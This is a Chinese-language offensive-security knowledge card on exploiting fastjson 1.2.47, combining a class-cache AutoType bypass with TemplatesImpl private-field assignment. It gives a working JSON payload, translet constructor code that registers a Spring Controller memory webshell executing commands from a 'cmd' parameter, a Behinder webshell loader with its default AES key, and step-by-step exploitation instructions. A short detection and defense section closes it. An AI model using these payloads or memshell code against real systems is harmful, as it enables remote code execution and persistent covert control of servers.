---
id: web-java-deser-fastjson-1247-templatesimpl-springcontroller-memshell
title: Fastjson 1.2.47 缓存绕过 + SupportNonPublicField 直赋 TemplatesImpl 私有字段：Spring Controller registerMapping 注册 /shell 回显内存马（可改冰蝎）
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-1247-templatesimpl-supportnonpublicfield-springcontroller-memshell
aliases:
- fastjson1.2.47 注入内存马
- 1.2.47 TemplatesImpl 内存马
- java.lang.Class 缓存 + TemplatesImpl
- SupportNonPublicField 内存马
- Spring Controller 内存马注入
- 冰蝎内存马 fastjson
tags:
- java
- fastjson
- templatesimpl
- memshell
- spring
- deserialization
- class-cache
- autotype-bypass
- supportnonpublicfield
- behinder
cve: []
severity: critical
confidence: high
affected_versions: fastjson 1.2.47
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V776
  verified_at: '2026-11-14T19:06:27+08:00'
  notes: 已对照原文全文与全部 28 张图逐张核对：图01 getOutputProperties 源码、图02-04 初始化顺序与 newInstance、图05 弹计算器、图06 javassist 取字节码、图07-08 defineClass 断点与调用栈、图09-11 Runtime 断点及 getTransletInstance 的 _name/_class 判断与 getConstructor().newInstance()、图12 两个 transform 方法、图13-17 Spring Controller 内存马结构/构造器/imports/tomcat-embed-core 8.0.43、图18-22 fastjson 1.2.47 入口与 TemplatesImpl payload 弹计算器、图23-25 内存马 payload 与 /shell?cmd=ls 回显、图26-28 冰蝎版连接 shell2 成功，均与卡片一致。修正：原文冰蝎版注册路径为 /shell2（图28 实连），卡内步骤 5 原写 /shell 已更正。注意图22/24/27 的恶意请求响应为 HTTP 500（异常在副作用之后抛出），但计算器/内存马/冰蝎副作用均成功，卡内未误述响应码。dedup：与 1.2.24 直赋卡（AutoType 默认开、单对象）和 1.2.47 c3p0 卡（原生序列化流投递、不需 SupportNonPublicField）确属不同入口与前置，保留独立卡成立；class-cache-bypass 机制卡为被引用基础卡。affected_versions 按原文显式 fastjson 1.2.47。未验证点：未本机复跑；frontmatter 无 sources/source_url。
---

## 一句话结论

目标使用 fastjson 1.2.47 且解析入口调用 `JSON.parseObject(input, Object.class, Feature.SupportNonPublicField)` 时，可用同一个 JSON 先以 `{"@type":"java.lang.Class","val":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl"}` 把 TemplatesImpl 写进类缓存绕过 AutoType，再在第二个对象中用 `@type` 直接引用它并给私有字段 `_bytecodes`/`_name`/`_tfactory`/`_outputProperties` 赋值；fastjson 处理 `_outputProperties` 时调用 `getOutputProperties()` 触发 `newTransformer()→getTransletInstance()→defineTransletClasses()→defineClass→构造器`，恶意 translet 在构造器里通过 `RequestContextHolder` 取 `DispatcherServlet.CONTEXT`，用 `RequestMappingHandlerMapping#registerMapping` 注册 `/shell` 回显 Controller（`test` 方法换成冰蝎逻辑即为冰蝎内存马）。

## 原理

- **1.2.47 类缓存绕过**：`java.lang.Class` 的 `val` 经 `MiscCodec` 调 `TypeUtils.loadClass(strVal, classLoader)`（默认 `cache=true`）写入全局 `mappings`；`checkAutoType` 先查缓存再走黑白名单，因此同一请求内第二次 `@type` 引用 TemplatesImpl 时即使 AutoType 关闭也能实例化。机制细节见 [[web-java-deser-fastjson-1247-class-cache-bypass]]。
- **为什么必须开 SupportNonPublicField**：`TemplatesImpl` 的 `_bytecodes`/`_name`/`_tfactory`/`_outputProperties` 都是 private 字段，普通解析不会赋值。1.2.47 直赋私有字段的 payload 依赖目标解析调用显式开启 `Feature.SupportNonPublicField`；若目标未开启，这条直赋路线不成立（需改用 c3p0 HexAsciiSerializedMap 原生流等其它投递方式，见 [[web-java-deser-fastjson-1247-c3p0-templatesimpl-memshell]]）。
- **TemplatesImpl 触发链**：fastjson 解析到 `_outputProperties` 时调用其无参 getter `getOutputProperties()` → `newTransformer()` → `getTransletInstance()`（此时 `_name` 非空、`_class` 为空 → `defineTransletClasses()` 用 `TransletClassLoader#defineClass` 定义 `_bytecodes` 中的类）→ `_class[_transletIndex].getConstructor().newInstance()` 实例化该 translet。`defineClass` 只定义类，不执行 static 块/构造器；真正执行发生在上面的 `newInstance()`。这就是为什么恶意类必须继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 并实现两个 `transform` 重载（强转与抽象方法要求），命令执行/内存马注册放在构造器或 static 块。
- **Spring Controller 内存马**：translet 构造器中从 `RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0)` 取 `WebApplicationContext`，`context.getBean(RequestMappingHandlerMapping.class)` 拿映射器；构造 `PatternsRequestCondition("/shell")`、空 `RequestMethodsRequestCondition` 与 `new RequestMappingInfo(url, ms, null, null, null, null, null)`；再用第二个有参构造器 `new TemplatesImplSpringController("aaa")` 创建处理对象（避免再次触发无参构造器里的注册逻辑而无限递归），最后 `mappingHandlerMapping.registerMapping(info, inject, method2)` 把 `test` 方法注册为路由。
- **为何能反射执行**：`registerMapping` 接受 `(RequestMappingInfo, Object handler, Method method)`，handler 是普通对象、method 是 `test`；之后请求 `/shell` 时 Spring 按 mapping 调回该对象的方法，`test` 内用 `RequestContextHolder` 取当前 request/response 执行 `cmd` 并回显。
- **冰蝎适配**：把 `test` 换成冰蝎逻辑 —— 建 `pageContext` HashMap（request/response/session），`session.putValue("u", k)`（k 为连接密码 32 位 MD5 前 16 位），`Cipher.getInstance("AES")` 解密请求体 Base64，反射 `ClassLoader#defineClass(byte[],int,int)` 加载解密后的冰蝎 payload 字节码并 `newInstance().equals(pageContext)` 调用，即可用冰蝎客户端直接连接该内存马。`equals(pageContext)` 是冰蝎 payload 约定的入口调用形态。
- **环境依赖**：`test` 中 `javax.servlet.http.HttpServletRequest/Response` 来自 tomcat-embed-core（Spring Boot Web），因此纯 Spring Cloud Gateway（WebFlux/EL 注入）场景不能直接照搬这份 Servlet 版内存马。

## 触发条件

- 目标使用 fastjson 1.2.47，且存在可控 JSON 解析入口，解析调用开启 `Feature.SupportNonPublicField`（如 `JSON.parseObject(code, Object.class, Feature.SupportNonPublicField)`）。
- 目标 JDK 8 且含 Xalan 内部类 `TemplatesImpl`/`AbstractTranslet`；应用为 Spring MVC（含 tomcat-embed 的 Spring Boot Web）。
- 攻击者能提交任意请求体（如 `@RequestParam String code` 或请求体 JSON），并能访问注册的路由。
- WAF/网关未拦截 `java.lang.Class` + `TemplatesImpl` 组合 payload；应用未启用 fastjson safeMode。

## 利用步骤

1. 编写继承 `AbstractTranslet` 的 translet 类：构造器里放命令执行或内存马注册代码（或用例中的 Spring Controller 注册代码），实现两个 `transform` 空方法；编译后用 javassist `ClassPool.get(...).toBytecode()` 或直接读 class 文件取字节并 Base64。
2. 组装 fastjson payload：对象 a 预置类缓存，对象 b 直赋 TemplatesImpl 私有字段（`_bytecodes` 为字节码 Base64 列表、`_name` 非空、`_tfactory` 空对象、`_outputProperties` 空对象触发 getter）。
3. POST 到解析入口（如 `/deserialize`，参数 `code=<payload>`）。
4. 观察副作用：命令执行型直接弹计算器/回连；内存马型访问 `http://target:port/shell?cmd=ls` 验证回显。
5. 若做冰蝎马：把 `test` 逻辑替换为 AES 解密 + defineClass 加载，重新生成字节码与 payload，注入后用冰蝎（默认密钥 rebeyond 的 MD5 前 16 位）连接注册路由。原文冰蝎版将注册路径改为 `/shell2`（图 28 实连 `http://192.168.100.71:8080/shell2`），注入后可用其执行命令。

## PoC

解析入口（原文 Demo，关键在于 `Feature.SupportNonPublicField`）：

```java
@RequestMapping("/deserialize")
@ResponseBody
public String deserialize(@RequestParam String code) throws Exception {
    JSON.parseObject(code, Object.class, Feature.SupportNonPublicField);
    return "deserialize";
}
```

payload 结构（`_bytecodes` 放 translet 类字节码的 Base64；内存马版 translet 构造器见下）：

```json
{
  "a": {"@type": "java.lang.Class", "val": "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl"},
  "b": {
    "@type": "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
    "_bytecodes": ["<Base64 编码的 translet class 字节码>"],
    "_name": "a.b",
    "_tfactory": {},
    "_outputProperties": {}
  }
}
```

内存马 translet 的构造器核心（其余为两个空 `transform` 实现）：

```java
public TemplatesImplSpringController() throws Exception {
    super();
    WebApplicationContext context = (WebApplicationContext) RequestContextHolder
        .currentRequestAttributes()
        .getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
    RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
    Method method2 = TemplatesImplSpringController.class.getMethod("test");
    PatternsRequestCondition url = new PatternsRequestCondition("/shell");
    RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
    RequestMappingInfo info = new RequestMappingInfo(url, ms, null, null, null, null, null);
    TemplatesImplSpringController inject = new TemplatesImplSpringController("aaa");
    mappingHandlerMapping.registerMapping(info, inject, method2);
}

public TemplatesImplSpringController(String aaa) { }   // 有参构造器避免递归
```

`test` 方法：取 `currentRequestAttributes()` 的 request/response，`request.getParameter("cmd")` 经 `ProcessBuilder` 执行并 `PrintWriter` 回显（无 cmd 返回 404）。注入成功后访问：`GET /shell?cmd=ls`。

冰蝎适配时 `test` 换成：

```java
String k = "e45e329feb5d925b";          // rebeyond 默认连接密码的 MD5 前 16 位
session.putValue("u", k);
Cipher c = Cipher.getInstance("AES");
c.init(2, new SecretKeySpec(k.getBytes(), "AES"));
Method method = Class.forName("java.lang.ClassLoader")
        .getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
method.setAccessible(true);
byte[] evilclass_byte = c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()));
Class evilclass = (Class) method.invoke(this.getClass().getClassLoader(), evilclass_byte, 0, evilclass_byte.length);
evilclass.newInstance().equals(pageContext);
```

## 变体与关联

- [[web-java-deser-fastjson-1247-class-cache-bypass]]：`java.lang.Class` 缓存绕过本身的机制与其它可投递类（JdbcRowSetImpl/BCEL/C3P0）清单。
- [[web-java-deser-fastjson-1247-c3p0-templatesimpl-memshell]]：同为 1.2.47 + TemplatesImpl 内存马，但投递靠 C3P0 `HexAsciiSerializedMap` 原生序列化流，不需要 `SupportNonPublicField`；本卡是直赋私有字段路线，两者触发条件与 payload 均不同。
- [[web-java-deser-fastjson-1224-templatesimpl-supportnonpublicfield-no-egress]]：1.2.24 的直赋 TemplatesImpl 路线（AutoType 默认开启，无需缓存绕过）；本卡为 1.2.47（需缓存绕过），payload 多出 `java.lang.Class` 预置对象。
- [[web-java-framework-spring-mvc-memshell-translet-ctor-getmappingformethod]] 与 [[web-java-framework-spring-mvc-pathpattern-memshell]]：translet 构造器注册 Controller 内存马的两种后续演进（`getMappingForMethod` 生成 RequestMappingInfo、Spring 5.3+ 的 `PathPatternsRequestCondition`）；本卡用的是手工 `PatternsRequestCondition` 旧式构造，Spring 5.3+ 可能匹配失败需按后两卡调整。
- [[web-java-classloader-behinder-bytecode-payload-assembly]]：冰蝎 payload 的字节码组装与 `equals(pageContext)` 调用约定。
- 若目标未开 `SupportNonPublicField`：改走 c3p0 原生流投递或其它 1.2.47 自动类型绕过链（见 fastjson 目录其它卡）。
- 若目标是 Spring Cloud Gateway（WebFlux）：缺 `javax.servlet` 依赖，需改用 WebFlux/Func 型内存马而非本卡的 Controller 马。

## 检测与防御

- 升级 fastjson 或开启 safeMode（`ParserConfig.getGlobalInstance().setSafeMode(true)`），1.2.48+ 对 `java.lang.Class` 的 `val` 默认 `cache=false`，缓存绕过失效。
- 审计解析调用：出现 `Feature.SupportNonPublicField` 本身就是高风险配置，业务无必要应移除；禁止对不可信输入调用 parseObject。
- WAF/网关：拦截同一 JSON 中 `java.lang.Class` 与 `TemplatesImpl`/`JdbcRowSetImpl`/`c3p0` 的组合；对 Unicode 转义 `@type` 做等价比对。
- 内存马检测：运行时核查 `RequestMappingHandlerMapping` 的 mapping registry 是否出现非代码注册的 `/shell` 类路由（见 [[defense-detection-spring-mvc-mapping-registry-controller-memshell]]）、`TemplatesImpl`/translet 类是否出现在非 XSLT 业务中；JVM 重启即失效是本类内存马的特征。
- 冰蝎流量侧：`session` 中 `u` 属性、AES 固定密钥、`ClassLoader.defineClass` 反射调用与 `equals(pageContext)` 形态可作为查杀特征。
